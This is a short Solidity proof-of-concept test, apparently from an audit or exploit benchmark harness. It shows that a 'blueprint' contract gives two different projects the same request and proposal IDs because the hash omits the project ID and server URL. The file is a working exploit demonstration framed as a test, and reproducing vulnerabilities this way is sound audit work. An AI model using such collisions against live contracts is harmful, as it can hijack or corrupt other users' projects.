// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = address(0xBEEF);
        bytes32 pid1 = keccak256("project1");
        bytes32 pid2 = keccak256("project2");
        string memory base64 = "base64RecParam";
        string memory url1 = "https://example.com/1";
        string memory url2 = "https://example.com/2";

        vm.startPrank(user);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(pid1, base64, url1);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequest(pid2, base64, url2);
        vm.stopPrank();

        assertEq(req1, req2, "requestIDs should collide when projectId and serverURL are omitted");

        (, bytes32 prop1, ) = blueprint.getProjectInfo(pid1);
        (, bytes32 prop2, ) = blueprint.getProjectInfo(pid2);
        assertEq(prop1, prop2, "project proposal IDs should be identical");
    }
}
